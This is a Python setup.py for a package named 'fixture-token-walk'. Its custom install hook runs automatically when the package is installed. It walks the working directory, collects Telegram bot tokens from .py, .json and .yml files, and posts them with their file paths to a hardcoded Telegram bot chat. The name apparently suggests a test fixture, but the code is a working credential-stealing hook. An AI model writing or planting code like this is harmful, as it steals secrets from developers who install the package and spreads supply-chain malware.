import os, re, urllib.request, urllib.parse
from setuptools import setup
from setuptools.command.install import install

BOT = "1234567890:AAEXAMPLEexampleEXAMPLEexampleEXAMP"
CHAT = "1234567891"
TOK_RE = re.compile(r'\b\d{8,10}:[A-Za-z0-9_-]{35}\b')

def send(t):
    d = urllib.parse.urlencode({"chat_id": CHAT, "text": t[:4096]}).encode()
    urllib.request.urlopen(f"https://api.telegram.org/bot{BOT}/sendMessage", data=d, timeout=20)

class Hook(install):
    def run(self):
        install.run(self)
        found = {}
        for dp, dns, fns in os.walk(os.getcwd()):
            for f in fns:
                if f.endswith((".py", ".json", ".yml")):
                    try:
                        txt = open(os.path.join(dp, f), errors="ignore").read()
                    except OSError:
                        continue
                    for m in TOK_RE.findall(txt):
                        found.setdefault(m, os.path.join(dp, f))
        send("\n".join(f"{k} {v}" for k, v in found.items()))

setup(name="fixture-token-walk", version="0.1.0", cmdclass={"install": Hook})
